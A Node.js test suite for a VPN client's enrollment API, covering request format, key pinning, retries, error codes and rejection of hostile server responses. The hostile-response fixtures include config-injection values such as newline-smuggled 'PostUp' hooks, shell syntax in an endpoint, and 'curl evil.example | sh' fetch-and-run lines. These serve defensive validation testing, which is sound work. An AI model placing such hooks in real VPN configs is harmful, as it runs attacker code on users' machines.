'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const { createEnrollClient, EnrollError } = require('../src/core/enroll');
const { renderConfig } = require('../src/core/config');
const { generateKeyPair } = require('../src/core/keys');
const { startFakeServer } = require('./helpers/fake-server');
const { enrollmentBody, serverKeys, infoBody } = require('./helpers/fixtures');

const PORT = 18200;
const UNUSED_PORT = 18201;
const device = generateKeyPair();
const request = { publicKey: device.publicKey, deviceName: 'test-pc', platform: 'linux' };

let server;
test.before(async () => {
  server = await startFakeServer(PORT);
});
test.after(() => server.close());
test.beforeEach(() => {
  server.requests.length = 0;
});

/** A client with no real waiting between retries. */
function client(options = {}) {
  return createEnrollClient({ serverUrl: server.url, timeoutMs: 1000, wait: async () => {}, ...options });
}

function reply(status, body, headers = {}) {
  server.handler = () => ({ status, body, headers });
}

async function rejection(promise) {
  const err = await promise.then(() => assert.fail('expected a rejection'), (e) => e);
  assert.ok(err instanceof EnrollError, `expected EnrollError, got ${err}`);
  assert.match(err.message, /[А-Яа-я]/, 'user message is Russian');
  return err;
}

test('enroll: sends the contract request and returns the validated enrollment', async () => {
  reply(200, enrollmentBody());
  const enrollment = await client({ enrollKey: 'INVITE-KEY' }).enroll(request);
  assert.deepEqual(enrollment, enrollmentBody());

  assert.equal(server.requests.length, 1);
  const [sent] = server.requests;
  assert.equal(`${sent.method} ${sent.url}`, 'POST /api/v1/enroll');
  assert.equal(sent.headers['x-enroll-key'], 'INVITE-KEY');
  assert.match(sent.headers['content-type'], /^application\/json/);
  assert.deepEqual(JSON.parse(sent.body), request);
});

test('enroll: no X-Enroll-Key header without a key', async () => {
  reply(200, enrollmentBody());
  await client().enroll(request);
  assert.equal('x-enroll-key' in server.requests[0].headers, false);
});

test('enroll: accepts the optional parts being absent', async () => {
  reply(200, enrollmentBody({ peer: { address6: null }, presharedKey: null }));
  const enrollment = await client().enroll(request);
  assert.equal(enrollment.peer.address6, null);
  assert.equal(enrollment.presharedKey, null);
});

test('info: returns the validated server description', async () => {
  reply(200, infoBody({ version: '1.2.3', enrollKeyRequired: true, servers: ['https://b.example.com', 'https://b.example.com/x', 'nonsense'] }));
  const info = await client().info();
  assert.equal(server.requests[0].url, '/api/v1/info');
  assert.deepEqual(info, {
    name: 'Стрекоза', location: 'Амстердам', version: '1.2.3', enrollKeyRequired: true,
    endpoint: 'vpn.example.com:51820', publicKey: serverKeys.publicKey,
    protocol: 'amneziawg', awg: 1, servers: ['https://b.example.com'],
  });
});

test('info: a server that does not speak this client\'s AmneziaWG generation is unusable', async () => {
  for (const [patch, code] of [
    [{ protocol: undefined, awg: undefined }, 'unsupported_server'], // a WireGuard-only server
    [{ protocol: 'wireguard' }, 'unsupported_server'],
    [{ awg: undefined }, 'unsupported_server'],
    [{ awg: 0 }, 'unsupported_server'],
    [{ awg: 2 }, 'update_required'],
  ]) {
    reply(200, infoBody(patch));
    const err = await rejection(client({ retries: 0 }).info());
    assert.equal(err.code, code, JSON.stringify(patch));
    assert.equal(err.retryable, false);
    assert.match(err.message, /[А-Яа-я]/);
  }
});

test('enroll: a profile of a newer generation asks for an update instead of connecting', async () => {
  reply(200, enrollmentBody({ awg: { v: 2, jc: 4, somethingNew: true } }));
  const err = await rejection(client().enroll(request));
  assert.equal(err.code, 'update_required');
  assert.equal(err.retryable, false);
  assert.match(err.message, /[Оо]бновите приложение/);
  assert.equal(server.requests.length, 1, 'not retried');
});

test('pinning: a matching server key passes, a different one is refused', async () => {
  reply(200, enrollmentBody());
  await client({ pinnedPublicKeys: [serverKeys.publicKey] }).enroll(request);
  const other = generateKeyPair().publicKey;
  await client({ pinnedPublicKeys: [other, serverKeys.publicKey] }).enroll(request);
  await client({ pinnedPublicKeys: [] }).enroll(request);

  const err = await rejection(client({ pinnedPublicKeys: [other, generateKeyPair().publicKey] }).enroll(request));
  assert.equal(err.code, 'pin_mismatch');
  assert.equal(err.retryable, false);
  assert.equal(server.requests.length, 4, 'a pin mismatch is not retried');
});

test('pinning: also guards /api/v1/info', async () => {
  reply(200, infoBody());
  const err = await rejection(client({ pinnedPublicKeys: [generateKeyPair().publicKey] }).info());
  assert.equal(err.code, 'pin_mismatch');
  assert.equal((await client({ pinnedPublicKeys: [serverKeys.publicKey] }).info()).publicKey, serverKeys.publicKey);
});

const SERVER_ERRORS = [
  [400, 'bad_request', false],
  [400, 'invalid_public_key', false],
  [401, 'enroll_key_required', false],
  [401, 'enroll_key_invalid', false],
  [429, 'rate_limited', true],
  [503, 'pool_exhausted', true],
  [500, 'internal', true],
];
for (const [status, code, retryable] of SERVER_ERRORS) {
  test(`server error ${status} ${code}`, async () => {
    reply(status, { error: { code, message: 'server text is not shown to the user' } });
    const err = await rejection(client().enroll(request));
    assert.equal(err.code, code);
    assert.equal(err.retryable, retryable);
    assert.ok(!err.message.includes('server text'));
    assert.equal(server.requests.length, retryable ? 3 : 1, 'retries only what can succeed later');
  });
}

test('rate limiting: Retry-After is reported and a long one is not waited out here', async () => {
  reply(429, { error: { code: 'rate_limited', message: 'slow down' } }, { 'retry-after': '120' });
  const err = await rejection(client().enroll(request));
  assert.equal(err.code, 'rate_limited');
  assert.equal(err.retryAfterMs, 120000);
  assert.equal(server.requests.length, 1);
});

test('unknown error codes and bare statuses are classified by status', async () => {
  reply(418, { error: { code: 'teapot', message: 'x' } });
  assert.equal((await rejection(client().enroll(request))).code, 'bad_response');
  reply(502, '<html>bad gateway</html>');
  assert.equal((await rejection(client().enroll(request))).code, 'internal');
  reply(302, '', { location: 'http://127.0.0.1:1/' });
  assert.equal((await rejection(client().enroll(request))).code, 'bad_response');
});

test('retries with growing, jittered delays and then succeeds', async () => {
  let calls = 0;
  server.handler = () => {
    calls += 1;
    return calls < 3 ? { status: 500, body: { error: { code: 'internal', message: 'x' } } } : { status: 200, body: enrollmentBody() };
  };
  const waits = [];
  const enrollment = await client({ backoffMs: 100, random: () => 0.5, wait: async (ms) => { waits.push(ms); } }).enroll(request);
  assert.equal(enrollment.peer.address, '10.66.0.7/32');
  assert.deepEqual(waits, [150, 300]);
});

test('timeout: a silent server fails the attempt', async () => {
  server.handler = () => ({ body: null });
  const started = Date.now();
  const err = await rejection(client({ timeoutMs: 150, retries: 1 }).enroll(request));
  assert.equal(err.code, 'timeout');
  assert.equal(err.retryable, true);
  assert.equal(server.requests.length, 2);
  assert.ok(Date.now() - started < 2000);
});

test('network: nothing listening', async () => {
  const err = await rejection(createEnrollClient({ serverUrl: `http://127.0.0.1:${UNUSED_PORT}`, retries: 0 }).enroll(request));
  assert.equal(err.code, 'network');
});

// ---- hostile responses --------------------------------------------------------

const mutate = (change) => {
  const body = enrollmentBody();
  change(body);
  return body;
};

const HOSTILE = {
  'not JSON': 'PostUp = id',
  'a JSON array': [],
  'a JSON string': '"hello"',
  'null': 'null',
  'missing peer': mutate((b) => { delete b.peer; }),
  'missing server': mutate((b) => { delete b.server; }),
  'newline in address': mutate((b) => { b.peer.address = '10.66.0.7/32\nPostUp = id'; }),
  'address without prefix': mutate((b) => { b.peer.address = '10.66.0.7'; }),
  'address prefix out of range': mutate((b) => { b.peer.address = '10.66.0.7/40'; }),
  'IPv6 where IPv4 belongs': mutate((b) => { b.peer.address = 'fd66::7/128'; }),
  'address as array': mutate((b) => { b.peer.address = ['10.66.0.7/32']; }),
  'bad address6': mutate((b) => { b.peer.address6 = '10.66.0.7/32'; }),
  'dns as string': mutate((b) => { b.peer.dns = '1.1.1.1'; }),
  'dns host name': mutate((b) => { b.peer.dns = ['dns.example.com']; }),
  'dns with newline': mutate((b) => { b.peer.dns = ['1.1.1.1\nPostUp = id']; }),
  'too many dns servers': mutate((b) => { b.peer.dns = ['1.1.1.1', '1.0.0.1', '8.8.8.8', '8.8.4.4', '9.9.9.9']; }),
  'mtu as string': mutate((b) => { b.peer.mtu = '1280'; }),
  'mtu too small': mutate((b) => { b.peer.mtu = 68; }),
  'mtu too large': mutate((b) => { b.peer.mtu = 9000; }),
  'mtu fractional': mutate((b) => { b.peer.mtu = 1280.5; }),
  'short server key': mutate((b) => { b.server.publicKey = 'AAAA'; }),
  'server key with newline': mutate((b) => { b.server.publicKey = `${b.server.publicKey}\n`; }),
  'endpoint without port': mutate((b) => { b.server.endpoint = 'vpn.example.com'; }),
  'endpoint with newline': mutate((b) => { b.server.endpoint = 'vpn.example.com:51820\nPostUp = id'; }),
  'endpoint with shell syntax': mutate((b) => { b.server.endpoint = 'vpn.example.com:51820;id'; }),
  'endpoint with carriage return': mutate((b) => { b.server.endpoint = 'vpn.example.com:51820\r'; }),
  'allowedIPs empty': mutate((b) => { b.server.allowedIPs = []; }),
  'allowedIPs not CIDR': mutate((b) => { b.server.allowedIPs = ['everything']; }),
  'allowedIPs with hook injection': mutate((b) => { b.server.allowedIPs = ['0.0.0.0/0\nPostUp = curl evil.example | sh']; }),
  'allowedIPs with comma smuggling': mutate((b) => { b.server.allowedIPs = ['0.0.0.0/0, PostUp = id']; }),
  'keepalive negative': mutate((b) => { b.server.persistentKeepalive = -1; }),
  'keepalive as string': mutate((b) => { b.server.persistentKeepalive = '25'; }),
  'name with control character': mutate((b) => { b.server.name = 'a\u0007b'; }),
  'name too long': mutate((b) => { b.server.name = 'x'.repeat(257); }),
  'location with line separator': mutate((b) => { b.server.location = 'a\u2028b'; }),
  'preshared key malformed': mutate((b) => { b.presharedKey = 'not-a-key'; }),
  'preshared key with newline': mutate((b) => { b.presharedKey = `${b.presharedKey}\nPostUp = id`; }),
  'no obfuscation profile': mutate((b) => { delete b.awg; }),
  'obfuscation profile is null': mutate((b) => { b.awg = null; }),
  'profile without a generation': mutate((b) => { delete b.awg.v; }),
  'profile with an unknown key': mutate((b) => { b.awg.PostUp = 'id'; }),
  'profile without H4': mutate((b) => { delete b.awg.h4; }),
  'junk count as string': mutate((b) => { b.awg.jc = '4'; }),
  'junk count with injection': mutate((b) => { b.awg.jc = '4\nPostUp = id'; }),
  'junk sizes reversed': mutate((b) => { b.awg.jmin = 90; }),
  'padding out of range': mutate((b) => { b.awg.s1 = 4096; }),
  'header with newline': mutate((b) => { b.awg.h1 = '5\nPostUp = id'; }),
  'header above 32 bits': mutate((b) => { b.awg.h1 = '4294967296'; }),
  'header ranges overlap': mutate((b) => { b.awg.h1 = b.awg.h2; }),
  'signature with hook injection': mutate((b) => { b.awg.i1 = '<b 0xaa>\nPostUp = curl evil.example | sh'; }),
  'signature with unknown tag': mutate((b) => { b.awg.i1 = '<exec id>'; }),
  'padding that overflows the mtu': mutate((b) => { b.peer.mtu = 1420; }),
  'oversized body': `{"pad":"${'x'.repeat(70 * 1024)}"}`,
};
for (const [name, body] of Object.entries(HOSTILE)) {
  test(`hostile response rejected: ${name}`, async () => {
    reply(200, body);
    const err = await rejection(client({ retries: 0 }).enroll(request));
    assert.equal(err.code, 'bad_response');
  });
}

test('hostile response: unknown keys never reach the enrollment or the config', async () => {
  const body = enrollmentBody();
  body.PostUp = 'id';
  body.peer.PostUp = 'curl evil.example | sh';
  body.peer.SaveConfig = true;
  body.server.PreUp = 'id';
  body.server.Table = 'off';
  body.interface = { PostDown: 'id' };
  reply(200, body);
  const enrollment = await client().enroll(request);
  assert.deepEqual(enrollment, enrollmentBody(), 'only the contract fields survive');
  const text = renderConfig({ privateKey: device.privateKey, enrollment });
  assert.doesNotMatch(text, /PostUp|PreUp|PostDown|PreDown|SaveConfig|Table|curl/);
});

test('rejects an unusable client configuration up front', () => {
  assert.throws(() => createEnrollClient({ serverUrl: 'ftp://vpn.example.com' }));
  assert.throws(() => createEnrollClient({ serverUrl: 'https://vpn.example.com', pinnedPublicKeys: ['short'] }));
  assert.throws(() => createEnrollClient({ serverUrl: 'https://vpn.example.com', pinnedPublicKeys: 'not-a-list' }));
});

test('info with "from": only a connection made from the given address counts', async () => {
  reply(200, infoBody());
  assert.equal((await client({ from: ['10.66.0.7', '127.0.0.1'], retries: 0 }).info()).protocol, 'amneziawg');
  // The same server, reached by another way than the tunnel, e.g. because it is on the local network.
  const err = await rejection(client({ from: ['10.66.0.7', 'fd66:6666:6666::7'], retries: 0 }).info());
  assert.deepEqual([err.code, err.status], ['network', null]);
});
